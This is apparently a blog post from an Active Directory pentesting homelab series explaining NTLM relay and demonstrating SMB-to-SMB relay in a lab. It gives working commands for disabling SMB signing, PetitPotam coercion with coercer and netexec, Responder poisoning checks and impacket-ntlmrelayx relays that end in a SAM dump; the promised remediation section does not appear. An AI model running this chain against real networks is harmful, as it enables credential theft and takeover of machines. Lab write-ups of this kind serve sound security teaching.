---
title: "Relay Attack : SMB to SMB"
pubDatetime: 2026-12-17T00:00:00Z
description: "This post follows the Homelab we set up earlier (Homelab 2). This time I'll be covering NTLM relay, and for the practical example we'll use our…"
category: "Active Directory Pentesting"
tags:
  - "Active Directory Pentesting"
  - "Active Directory"
  - "Homelab"
---
## Context : 

This post follows the Homelab we set up earlier (Homelab 2). This time I'll be covering NTLM relay, and for the practical example we'll use our homelab.

This is going to be a series since there's a lot to cover here (SMB to LDAP, MSSQL, RDP...), and for this first one we'll focus on SMB to SMB. We'll start with a quick intro to what NTLM relay even is and why it works, then get into the SMB to SMB relay itself, where we'll see why relaying a machine account is kinda useless and a user is the way to go, and finally a remediation part.


## What is NTLM Relay ? 

Before we relay anything, let's actually understand what NTLM relay is, because once the idea clicks the rest of the post is just details.

When a user (or a machine) authenticates to a service over NTLM, it's a challenge-response thing. Roughly:

1. The client says "hey, I wanna authenticate" (NEGOTIATE).
2. The server replies with a random challenge (a nonce).
3. The client takes that challenge, mixes it with its NT hash, and sends back a response.

The server never sees the password or the hash, it just checks (with the help of the DC) that the response is valid, and if it is, you're in.

**Here's the thing :** 
- The response the client computes isn't tied to who it's talking to. It's built from the challenge and the hash, that's it.
- NTLM doesn't bind the authentication to the server it was actually meant for.
- So if we can get a victim to authenticate to us, we can take those messages and forward them to a completely different server, and that server has no idea the auth was never meant for it.

That's the whole attack. We don't crack the hash, we don't even see it. We just sit in the middle and pass the victim's authentication along to someone else, live, and we come out the other side with a session as them.

<img width="1980" height="705" alt="ntlm-relay-flow" src="https://github.com/user-attachments/assets/93f68ef8-b0a3-4da0-bff0-26370350ca8e" />

**But how do we get the victim to authenticate to us ?**

We don't get to decide when people authenticate ..., so we make them. This is called coercion, and there's a few ways to do it :

- **LLMNR / NBT-NS poisoning** : when a machine tries to resolve a name that DNS doesn't know, it basically shouts on the local network "does anyone know who \\fileserver is ?". With a tool like Responder we answer "yeah that's us", and the victim happily authenticates to us.
- **Coercion tools** : stuff like PetitPotam, PrinterBug, etc. that straight up force a machine to authenticate to whatever host we point it at.

Either way the goal is the same : get that authentication flowing towards our machine so we have something to relay.

**Relay it to what ?**

Once we've got a live authentication in our hands, we can forward it to pretty much anything that speaks NTLM : SMB, LDAP, MSSQL, HTTP, RDP ... and each target unlocks something different. That's exactly why this is a series :)

For this first one we keep it simple : SMB to SMB.


## SMB Signing : 

So we can forward a victim's authentication to another SMB server... but can we always ? Not quite. This is where **SMB signing** comes in, and it's the single most important thing to understand for this attack.

**SMB signing** is an integrity check. When it's on, every single SMB message gets a **signature** attached to it, and that **signature** is computed using **the session key.** The server checks the signature on every packet, and if it doesn't match, the packet gets dropped.

Here's why that completely ruins it for us : **the session key** is derived from the **user's NT hash.** And remember the whole point of relaying : we never had the hash. The victim did all the crypto on their side, we just forwarded the blobs. So we can pass the authentication through and the target might even accept it... but the moment it asks us to sign our next message, we're stuck. We can't compute a signature we don't have the key for.

- So as a Summary : If the target requires SMB signing, the relay is dead. No hash --> no session key --> no valid signature.

<img width="2062" height="937" alt="smb-signing-dark-v4" src="https://github.com/user-attachments/assets/10017317-540b-4bc9-a73a-22d08f3720a7" />

(This is also why relay isn't the same as pass the hash. If we actually had the hash, signing wouldn't stop us. Relay's whole premise is that we don't.)


### So who requires signing ?

This is the part that decides whether a host is even a valid target :

- **Domain Controllers** :  require signing by default. So relaying to a DC over SMB is a no-go, don't even bother.
- **Member servers / workstations** :  historically did not require it by default. They'll sign if the client wants to, but they don't force it. These are our targets.
- **The recent twist** : Windows 11 24H2 and Server 2025 now turn signing on by default for everything. So the free for all we used to have is slowly closing.

For our lab , i already modified the first Workstation so that SMB signing isn't enforced : 


## Finding relayable targets : 

Before relaying anything, we want to know which hosts in the network don't require signing. netexec makes this trivial :

```bash
nxc smb 10.10.10.0/24
```

<img width="2543" height="295" alt="image" src="https://github.com/user-attachments/assets/1337646b-b595-4ff9-8ccd-500790540181" />

In our case the Homelab had 2 Windows 11 24H2 , so the SMB signing is required by default , in most AD environment this is not the case, either they're using an older Build, or they remove it for compatibility issue  let's make it unenforced for the sake of the Demo : 

We can do that using Powershell , open an admin PS session : 

```powershell
Set-SmbServerConfiguration -RequireSecuritySignature $false -Force
```

Then we can verify the SMB configuration by running nxc again : 

<img width="2550" height="255" alt="image" src="https://github.com/user-attachments/assets/73b30209-7d66-43b2-9258-df2e49473544" />

We see that it says Signing:False , so we're good to go . 

( I also ran the same thing on the other WK as well so both have smb signing not required) .


## Relaying a Machine Account :

### If you're Following the Homelab (Workstation to Worskstation Won't Work) : Skip this if you're not following the Homelab . 

**Spoiler:** This will never work :) When I built the lab, I cloned the second machine, so both boxes ended up with the same machine SID. It's not really "authenticating to itself" though they're still two separate hosts. The catch is that since the August 2025 updates, Windows enforces SID uniqueness. So when WK01$ (SID X) authenticates to WK02 (also SID X), the target trips its machine-ID check, logs Event 6167 "partial mismatch in the machine ID" and just rejects the auth. Nothing to do with signing or relay protections — purely the cloned SID. 

Here's MS's own writeup if you wanna read more about this :

```text
https://support.microsoft.com/en-us/servicing/os/windows/docs/2025/10/kerberos-and-ntlm-authentication-failures-due-to-duplicate-sids
```

With that being said, this is the poc : 

Now that both machines are a relayable target, we'll first start by relaying the machine acc of WK01$ to the WK02 .

First we need the tool that will perform the relay, we'll use ntlmrelays from impacket : 

```bash
impacket-ntlmrelayx -smb2support -t smb://10.10.10.80
``` 

<img width="1377" height="842" alt="image" src="https://github.com/user-attachments/assets/bd81a824-0dc8-4438-bc40-f9c67496f729" />

Then we need to make the WK01 machine to authenticate to us , the easiest way is to coerce it using nxc or coercer, which will mainly abuse RPC to force the machine to callback to us , keep in mind when we say that the machine WK01 will authenticate to us , it will authenticate using the machine acc for that machine, which is WK01$ which is not a user account . 

Now we just trigger the coercion : 

```bash
coercer coerce -l 10.10.10.1 -t 10.10.10.60 -u test -p 'Password@123' -d 2sec.local
nxc smb 10.10.10.60 -u '' -p '' -M coerce_plus -o LISTENER=10.10.10.1 METHOD=PetitPotam
```

Unlike with the DC , in an ESC8, we can't trigger the coercion unless we have a valid account, since the DC sometimes exposes the EFSRPC/coercion pipes to unauthenticated callers (the original PetitPotam fame). But on Workstation that's not the case, since a regular workstation does not let an anonymous caller touch those RPC interfaces so we need to authenticate first to force the coercion. 

<img width="2237" height="197" alt="image" src="https://github.com/user-attachments/assets/1a650965-612e-4cf9-9d49-fd6c1f46d276" />

```bash
nxc smb 10.10.10.60 -u 'test' -p 'Password@123' -M coerce_plus -o LISTENER=10.10.10.1 METHOD=PetitPotam
```

<img width="2254" height="473" alt="image" src="https://github.com/user-attachments/assets/e684753b-4eca-410b-ae92-219283967a7e" />

This is expected in the lab tho. 


### General Machine Account Relay : 

Now in a normal scenario , you won't have the same SID issue we had earlier, in this case we're relaying a machine that wasn't cloned, the DC01 in this case : 

```bash
nxc smb 10.10.10.10 -u 'test' -p 'Password@123' -M coerce_plus -o LISTENER=10.10.10.1 METHOD=PetitPotam
```

<img width="2183" height="871" alt="image" src="https://github.com/user-attachments/assets/ff3cca44-14d2-4359-9857-b23843132063" />

We see that we get a connection this time, as the DC01$ machine on the WK02 machine. 

**Now the catch :**

- A machine account is only admin on its own machine, not the other machines :)
- For example even if we relay the DC01$ machine account which is LITERALLY THE Domain Contoller, we still don't have any useful permissions on the WK02 machine.
- That's exactly why relaying a machine account is useless in SMB to SMB, but a machine account can be a goldmine for other attacks like LDAP relay, but that's for a different blog.

**What we can do with it?**

Although we don't have that much privilege on other machines, we can still get something, we can't execute commands yes, but we can still access some shares , of course not the Admin$ nor the C$ share, but sometimes there might be some non default shares that are accessible by all machine accounts so u never know . 

To check the shares, we can use ntlmrelayx once again but with the `-socks` flag . 

```bash
ntlmrelayx -smb2support -t smb://10.10.10.80 -socks
```

<img width="2052" height="513" alt="image" src="https://github.com/user-attachments/assets/15321234-accd-4517-82d8-5d102a052a1b" />

Now we've got the socks connection set up, we can use proxychains to access commands using the session we just got . (i ll explain the ntlmrelayx flags in details later on).

```bash
proxychains smbclientng --no-pass -d 2SEC -u 'DC01$' -H 10.10.10.80
```

<img width="1551" height="870" alt="image" src="https://github.com/user-attachments/assets/19bfc057-58c2-4c58-963f-8d0b6a999cf6" />

As we can see we're not able to access the shares C$ and Admin$ as expected, but we can access the IPC$. Now let's move on to relaying users . 


## Relaying a User Account :


Now when it comes to user accounts, this may vary , since relaying a domain admin will grant us a full dump of the sam and lsa , whereas relaying a user that doesn't have any admin rights on the machine is basically useless. So in a way it's a matter of luck , **"Who is trying to login at that exact moment?"** . 

Now generally if LLMNR and NBTS are used, we will see a bunch of NTLMV2 hashes flying around the network, we can use our Responder in Analyze mode to check if this is the case first, if we confirm it , we setup the relay so that any NTLMV2 that we get, we immediately relay it on a list of targets that don't have SMB Signing . 

Now by default Ntlmrelayx will attempt to dump the SAM if we don't specify any flag . First we'll do it without any flags, then we'll get to the flags in details later on . 

First let's launch our Responder in Analyze mode to see if we have LLMNR in our domain. 

```bash
responder -I virbr-lab -A
```

<img width="1308" height="621" alt="image" src="https://github.com/user-attachments/assets/d9e06281-9ea6-4aec-8501-f6c507a22ff9" />

Perfect, we've see a bunch of LLMNR and NBT-NS requests, which means we can setup our relay server, and wait . For the target we'll put the WK02 (.80) since we already know smb signing is of , but in case we had a bunch of machines , we can put everything in a file and use the -t with and supply the file containing all the IP addresses .

```bash
ntlmrelayx -smb2support -t smb://10.10.10.80 
```

Let's try to trigger the auth by accessing a fake Share that doesn't exist.

<img width="1081" height="486" alt="image" src="https://github.com/user-attachments/assets/a5be9287-f68b-46bf-8a95-2ff74da77793" />

Now this will trigger a connection back to our fake smb server , then we'll relay that NTLMV2 to the WK02 that doesn't have the smb signing and that way we'll be able to dump the sam/lsa . 

<img width="1727" height="850" alt="image" src="https://github.com/user-attachments/assets/0a71996a-6ae6-4b1f-b289-15445f55575c" />

We see that we get the sam of that machine . 


